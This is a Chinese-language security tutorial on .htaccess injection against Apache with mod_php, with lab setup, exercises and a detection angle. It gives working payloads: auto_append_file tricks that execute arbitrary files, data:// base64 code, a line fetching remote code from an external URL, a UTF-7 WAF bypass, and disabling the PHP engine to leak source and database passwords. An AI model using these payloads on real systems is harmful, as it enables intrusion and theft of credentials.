htaccess 注入
========================================

本节导学
----------------------------------------
学完这一节，你能判断一个 Apache 站点是否允许 ``.htaccess`` 生效，能用它把一段 PHP 代码注入到目录里任意页面，并能辨认出"同一份配置在不同 PHP 版本下行为不同"的原因。
前置知识：``auto_prepend_file`` 与 ``auto_append_file`` 的语义见 ``language/php/backdoor``；PHP 配置级别见 ``language/php/config``。
真实工作中这项技能用在两处：只有上传点、没有文件包含时打通代码执行；应急时排查被塞进 ``.htaccess`` 的后门。

原理
----------------------------------------
``.htaccess`` 是 Apache 的目录级配置文件。Web 服务器在每个请求里向下查找 ``.htaccess``，把它当作配置合并进来；其中 ``php_value`` 与 ``php_flag`` 两个指令会把值转交给 PHP 模块，效果等同于在 php.ini 里写了同样的配置项。

生活化的类比：这像在每层楼的门口贴一张"本层特别规定"。物业（Apache）进门时先读这张纸，纸上的规定优先级高于总规定（php.ini）。问题是这张纸可以贴在"允许访客自己贴纸"的墙上——也就是目录可写且 ``AllowOverride`` 放开了对应权限的时候。

因果链压成一句：目录可写 → 能创建 ``.htaccess`` → ``AllowOverride`` 允许 ``FileInfo`` 与 ``Options`` → ``php_value`` 被转给 PHP → ``auto_append_file`` 指向任意文件或伪协议 → 请求任何 PHP 页面都会带上这段代码。

关键差别：``php_value`` 只对 ``mod_php`` 有效；PHP 以 FPM 运行时，Apache 不负责把这些值交给 PHP，这条路直接失效，改用 ``.user.ini``。

分类与判断
----------------------------------------
按载荷位置分四类，判据都是"能否写出这个文件"。
- 指向系统文件：``php_value auto_append_file /etc/hosts``，判据是"能把任意文件当 PHP 执行",常用于把已知内容读进响应。
- 指向自身：``auto_append_file .htaccess``，判据是自身可写且文件内有可执行片段。
- 指向伪协议：``data://`` 与 ``http://``，判据是 ``allow_url_include`` 是否打开。
- 指向上传文件：先传一个图片后缀的 PHP，再让配置指向它，判据是"上传目录与配置文件同目录"。

按手法分三类。
- 配置注入：改 ``php_value`` 系列，随版本与 SAPI 变化最大。
- 解析器操纵：``AddType``、``AddHandler``、``SetHandler``，让非 PHP 后缀被当 PHP 解析。
- 源码泄露：``php_flag engine 0``，让 PHP 不再解析，源码直接被下载。

前置知识速查
----------------------------------------
- ``AllowOverride`` 三档：``None`` 完全不读、``All`` 全放开、``FileInfo`` 只管指令类；``php_value`` 需要 ``FileInfo`` 与 ``Options``。
- 生效范围：``.htaccess`` 作用于所在目录及子目录，父目录不受影响。
- 语法要点：一行一个指令，注释用 ``#``；``php_value`` 用字符串值，``php_flag`` 用 ``On`` 或 ``Off``。
- ``allow_url_include``：默认 ``Off``，只有打开后才允许 ``data://``、``http://`` 这类 include。
- 版本差异：PHP 8.0 移除了 ``php://filter`` 中的 ``string.strip_tags``，也会让一部分老 payload 失效。

环境准备
----------------------------------------
- 起环境：``docker run --rm -p PORT:80 -v SOURCE_DIR:/var/www/html php:7.4-apache``。
- 开权限：在虚拟主机配置里写 ``<Directory /var/www/html>``、``AllowOverride All``、``</Directory>``，然后重启 Apache。
- 本地验证：``apachectl -t`` 检查配置语法，``curl -s http://TARGET/`` 确认服务在跑。
- 观察手段：``tail -f /var/log/apache2/error.log``，语法错误会在这里给出具体行号。

第一步：把系统文件当 PHP 执行
----------------------------------------
::

    # 上传 .htaccess
    php_value auto_append_file /etc/hosts

    # 请求目录下任意 php 文件
    curl -s http://TARGET/upload/index.php

应看到：响应末尾多出 ``/etc/hosts`` 的内容，或一条 PHP 解析警告。判读要点：``/etc/hosts`` 里没有 ``<?php``，所以输出就是原文；若目标是纯文本内容，PHP 会把它当 HTML 直接吐出。

第二步：让 .htaccess 执行自身
----------------------------------------
把载荷写进 ``.htaccess`` 的注释里，再让配置指向自己。
::

    php_value auto_append_file .htaccess
    #<?php phpinfo();

应看到：访问该目录下任何 PHP 页面时执行 ``phpinfo()``。判读要点：``#`` 让 Apache 忽略这一行，但 PHP 追加执行时 ``#`` 只是普通字符，PHP 会在后续找到 ``<?php`` 标记并开始解析，所以同一个文件有两种读者。

第三步：用伪协议不落地执行
----------------------------------------
::

    php_flag allow_url_include 1
    php_value auto_append_file data://text/plain;base64,PD9waHAgcGhwaW5mbygpOw==
    # 等价的明文写法
    #php_value auto_append_file data://text/plain,%3C%3Fphp+phpinfo%28%29%3B
    # 也可以指向外部 URL
    #php_value auto_append_file https://example.com/evil-code.txt

应看到：请求任意 PHP 页面返回 ``phpinfo`` 输出。判读要点：``data://`` 里的内容必须是完整可执行的 PHP，base64 只影响传输形式，不影响执行；外部 URL 写法在实战里更稳，因为不依赖目标写权限之外的条件。

第四步：用 UTF-7 绕过字符检查
----------------------------------------
当目录里有 WAF 或人工检查盯着 ``<?php`` 时用这一手。
::

    php_flag zend.multibyte 1
    php_value zend.script_encoding "UTF-7"
    php_value auto_append_file .htaccess
    #+ADw?php phpinfo()+ADs

应看到：``phpinfo`` 正常输出。判读要点：打开 ``zend.multibyte`` 并声明脚本编码为 UTF-7 后，PHP 会先把文件按 UTF-7 解码，``+ADw`` 解码后就是 ``<``，于是文本里一个 ``<`` 都不出现。

第五步：关掉解析器拿源码
----------------------------------------
::

    php_flag engine 0

应看到：访问 ``http://TARGET/upload/index.php`` 时浏览器直接下载源码而不是执行。判读要点：这条不产生执行，只产生读取，适合在拿不到执行权时先捞配置与数据库口令。

验证与判读
----------------------------------------
- 成功的硬证据是"业务文件没改，但响应里出现了自己的代码产生的输出"。
- 失败时先查三件事：``AllowOverride`` 是否为 ``None``、PHP 是否以 FPM 运行、目录里是否存在同名文件被覆盖。
- ``Internal Server Error`` 基本就是语法错误，去 error.log 看具体行。
- 想确认配置有没有被读到，写一个 ``php_flag display_errors 1`` 再访问，报错变详细就说明生效了。

常见坑
----------------------------------------
- 现象：文件传上去了但毫无反应。原因：``AllowOverride None``，Apache 根本不读这个文件。
- 现象：只有 ``php_value`` 报错。原因：PHP 以 FPM 运行，``php_value`` 只能由 ``mod_php`` 处理。
- 现象：``data://`` 不执行。原因：``allow_url_include`` 仍是 ``Off``，且 ``php_flag`` 在部分版本不允许运行时打开。
- 现象：``.htaccess`` 被重命名成 ``htaccess``。原因：上传组件过滤点号开头，先确认落盘名再写配置。
- 现象：UTF-7 那一段没效果。原因：``zend.multibyte`` 在编译期就被关掉了，``php -i`` 里能看到。

练习
----------------------------------------
1. 用 ``AddType`` 让 ``.png`` 后缀被当作 PHP 解析，写出完整的 ``.htaccess``
2. 比较 ``auto_prepend_file`` 与 ``auto_append_file`` 在输出顺序上的差别，用一次请求证明
3. 目标 ``allow_url_include`` 关闭，仍有上传点，设计一条不依赖伪协议的执行链
4. 用 ``php_flag engine 0`` 读出一份配置文件，并说明为什么这不叫代码执行
5. 组合题：目录可写但 ``AllowOverride`` 只放开了 ``FileInfo``，判断哪些指令还能用

小结
----------------------------------------
原理：Apache 合并目录级配置，``php_value`` 把值交给 PHP，等价于改 php.ini。
判据：目录可写加 ``AllowOverride`` 放开，且 PHP 以 ``mod_php`` 运行，三个条件齐了才成立。
动作：先写配置再写载荷，用响应里的输出验证，拿不到执行就用 ``engine 0`` 换源码。

参考链接
----------------------------------------
- `Apache: AllowOverride 指令 <https://httpd.apache.org/docs/2.4/mod/core.html#allowoverride>`_
- `PHP: 以 Apache 模块方式安装 <https://www.php.net/manual/en/install.apache2.php>`_
- `PHP htaccess 注入备忘单 <https://github.com/sektioneins/pcc/wiki/PHP-htaccess-injection-cheat-sheet>`_
- `PHP: 核心 php.ini 指令 <https://www.php.net/manual/en/ini.core.php>`_